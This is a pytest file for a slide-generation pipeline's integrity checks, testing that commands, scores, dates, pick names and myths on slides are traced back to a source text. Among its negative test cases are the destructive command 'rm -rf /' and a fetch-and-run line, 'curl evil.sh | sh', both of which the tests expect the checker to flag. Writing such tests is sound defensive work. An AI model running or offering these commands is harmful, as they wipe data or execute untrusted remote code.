"""T430: a component's commands, figures, dates, names and myths are traced to the source."""

from __future__ import annotations

import pytest

from pipeline.integrity import (
    COMPONENT_CHECKS,
    back_components,
    check_deck,
    component_faults,
    gap_slides,
    slide_backed,
)

SOURCE = (
    "Ember-2 scored 41% on the Sorting test, which Epoch AI rated Poor. Higher scores are better. "
    "To try it, run `pip install ember==2.0` first. The release shipped on March 3, 2026. "
    "Many people believe that cats hate water, but that is a myth: many cats swim. "
    "Picks this week: Alpha, Beta and Gamma."
)


def _faults(slide, source=SOURCE):
    return [(".".join(map(str, p)), r) for p, r in component_faults(slide, source)]


def _paths(slide, source=SOURCE):
    return list(dict.fromkeys(p for p, _ in _faults(slide, source)))  # a path with two faults once


# ------------------------------------------------------------------ commands


def _howto(cmd):
    return {"type": "howto", "headline": "Install", "steps": [
        {"do": "Install the package first", "cmd": cmd}, {"do": "Try Ember 2"}, {"do": "Run the Sorting test"}]}


@pytest.mark.parametrize("cmd", ["pip install ember==2.0", "$ pip install ember==2.0", "`pip install ember==2.0`",
                                 "pip  install   ember==2.0"])
def test_a_command_the_source_states_is_backed(cmd):
    assert _paths(_howto(cmd)) == []


@pytest.mark.parametrize("cmd", ["pip install ember==9.9", "rm -rf /", "pip uninstall ember", "PIP INSTALL EMBER==2.0"])
def test_a_command_the_source_never_states_is_caught(cmd):
    assert _paths(_howto(cmd)) == ["steps.0.cmd"]


def test_a_step_command_is_checked_the_same_way():
    step = {"type": "step", "headline": "H", "step_no": 1, "step_of": 2, "instruction": "Install it.",
            "cmd": "curl evil.sh | sh"}
    assert _paths(step) == ["cmd"]
    assert _paths({**step, "cmd": "pip install ember==2.0"}) == []


# ------------------------------------------------------------------ figures, dates, maxima, directions


def _readout(**reading):
    return {"type": "readout", "headline": "Score", "reading": {"label": "Accuracy", **reading},
            "rows": [{"k": "Test", "v": "Sorting"}]}


def test_the_value_the_source_states_is_backed_and_an_invented_one_is_not():
    assert _paths(_readout(value=41, unit="%")) == []
    assert _paths(_readout(value=87, unit="%")) == ["reading.value"]


def test_an_invented_maximum_is_caught():
    assert _paths(_readout(value=41, max=50)) == ["reading.max"]
    assert _paths(_readout(value=41, max=41)) == []


def test_an_invented_direction_is_caught_and_a_stated_one_is_not():
    # "Accuracy" names its own direction; a vaguer measure needs the source to say it
    assert _paths(_readout(value=41, better="lower")) == ["reading.better"]
    assert _paths(_readout(value=41, better="higher")) == []
    quality = {"label": "Quality", "value": 41}
    assert _paths(_readout(**quality, better="higher"), "Quality was 41 on the Sorting test.") == ["reading.better"]
    assert _paths(_readout(**quality, better="higher"), "Quality was 41 on the Sorting test. Higher quality is better.") == []


def test_a_score_word_and_the_rater_must_be_in_the_source():
    assert _paths(_readout(value=41, word="Poor", by="Epoch AI")) == []
    assert _paths(_readout(value=41, word="Excellent", by="Gartner")) == ["reading.by", "reading.word"]


def _timeline(when, what="It shipped"):
    return {"type": "timeline", "headline": "T", "events": [
        {"when": when, "what": what}, {"when": "later", "what": "x"}, {"when": "soon", "what": "y"}]}


@pytest.mark.parametrize("when", ["March 3, 2026", "2026", "Mar 3"])
def test_a_date_in_the_source_is_backed(when):
    assert _paths(_timeline(when)) == []


@pytest.mark.parametrize("when", ["March 4, 2026", "March 3, 2027", "April 3, 2026", "Q3 2026", "2031"])
def test_an_invented_date_is_caught(when):
    assert _paths(_timeline(when)) == ["events.0.when"]


def test_a_figure_in_a_nested_sentence_is_checked():
    assert _paths(_timeline("2026", "Sales rose 73%")) == ["events.0.what"]
    changes = {"type": "changes", "headline": "C", "changes": [
        {"item": "Score", "before": "10%", "after": "41%"}, {"item": "B", "before": "x", "after": "y"}]}
    assert _paths(changes) == ["changes.0.before"]


def test_roadmap_items_are_checked_for_invented_dates():
    road = {"type": "roadmap", "headline": "R", "lanes": [
        {"key": "now", "label": "Now", "items": ["Ship in 2031"]}, {"key": "next", "label": "Next", "items": ["x"]}]}
    assert _paths(road) == ["lanes.0.items.0"]


# ------------------------------------------------------------------ names and myths


def _picks(*names):
    return {"type": "picks", "headline": "P", "picks": [{"name": n, "what": "picks this week"} for n in names]}


def test_a_pick_must_be_named_in_the_source():
    assert _paths(_picks("Alpha", "Beta", "Gamma")) == []
    assert _paths(_picks("Alpha", "Beta", "Omega")) == ["picks.2.name"]


def test_a_name_that_is_a_prefix_of_another_word_is_not_backed():
    assert _paths(_picks("Alp", "Beta", "Gamma")) == ["picks.0.name"]


def _myth(myth):
    return {"type": "mythbust", "headline": "M", "pairs": [
        {"myth": myth, "fact": "Cats hate water"}, {"myth": "Cats hate water", "fact": "Cats hate water"}]}


def test_a_myth_the_source_states_and_corrects_is_backed():
    assert _paths(_myth("Cats hate water")) == []


def test_a_myth_nobody_stated_is_caught():
    assert _paths(_myth("Dogs cannot see colours")) == ["pairs.0.myth"]


def test_a_myth_needs_the_source_to_correct_something():
    plain = "Cats hate water. Dogs cannot see colours."
    assert _paths(_myth("Cats hate water"), plain) == ["pairs.0.myth", "pairs.1.myth"]


# ------------------------------------------------------------------ what a fault means


def test_back_components_removes_droppable_facts_and_logs_the_rest_as_problems():
    slide = {"type": "readout", "headline": "S", "reading": {
        "label": "Acc", "value": 41, "max": 50, "better": "lower", "word": "Excellent", "by": "Epoch AI"},
        "rows": [{"k": "a", "v": "b"}]}
    fixed, bad = back_components([slide], SOURCE)
    assert bad == {}
    assert fixed[0]["reading"] == {"label": "Acc", "value": 41, "by": "Epoch AI"}
    assert slide["reading"]["max"] == 50  # the input is not touched


def test_back_components_flags_an_unbacked_required_fact_and_keeps_the_slide_to_judge():
    slide = _picks("Alpha", "Beta", "Omega")
    fixed, bad = back_components([slide], SOURCE)
    assert list(bad) == [id(fixed[0])] and "Omega" in bad[id(fixed[0])][0] and fixed[0] == slide


def test_a_removed_item_takes_its_emptied_list_with_it():
    step = {"type": "step", "headline": "H", "step_no": 1, "step_of": 2, "instruction": "Do it.",
            "path": ["Nowhere"]}
    fixed, bad = back_components([step], SOURCE)
    assert "path" not in fixed[0] and bad == {}


def test_several_removals_in_one_list_all_go():
    howto = {"type": "howto", "headline": "H", "needs": ["Foo", "Alpha", "Bar"], "steps": [
        {"do": "a", "cmd": "nope one"}, {"do": "b", "cmd": "nope two"}, {"do": "c"}]}
    fixed, bad = back_components([howto], SOURCE)
    assert fixed[0]["needs"] == ["Alpha"] and bad == {}
    assert all("cmd" not in s for s in fixed[0]["steps"])


def test_slides_that_are_not_components_are_returned_untouched():
    slides = [{"type": "point", "headline": "P", "bullets": ["Sales rose 73%"]}]
    fixed, bad = back_components(slides, SOURCE)
    assert fixed == slides and bad == {}


def test_slide_backed_is_the_one_gate_and_reads_components_too():
    assert slide_backed(_picks("Alpha", "Beta", "Gamma"), SOURCE)
    assert not slide_backed(_picks("Alpha", "Beta", "Omega"), SOURCE)
    assert not slide_backed(_readout(value=41, better="lower"), SOURCE)


def test_every_check_reaches_a_real_field_of_a_full_slide():
    """A path typo (``pair.*.myth``) would check nothing and nobody would see."""
    from pipeline.elements import COMPONENT_LIMITS
    from pipeline.integrity import _at
    from tests.component_decks import max_slide

    assert set(COMPONENT_CHECKS) <= set(COMPONENT_LIMITS) | {"flow"}
    loop = {"type": "flow", "headline": "L", "repeat": True, "steps": [{"label": "a"}] * 9}
    for kind, checks in COMPONENT_CHECKS.items():
        for pattern, _ in checks:
            assert list(_at(loop if kind == "flow" else max_slide(kind), pattern.split("."))), (kind, pattern)


# ------------------------------------------------------------------ the shared text checks see nested fields


def test_an_absence_claim_in_a_nested_field_is_found_by_check_deck():
    slide = {"type": "qa", "headline": "Q", "pairs": [
        {"q": "Is there research?", "a": "No studies exist on this."}, {"q": "b", "a": "c"}]}
    problems = check_deck([slide], [])
    assert problems and "absence" in problems[0]


def test_gap_slides_count_a_component_about_missing_material():
    qa = {"type": "qa", "headline": "Q", "pairs": [
        {"q": "What is known?", "a": "These sources do not say."}, {"q": "b", "a": "c"}]}
    assert gap_slides([qa]) == [1]
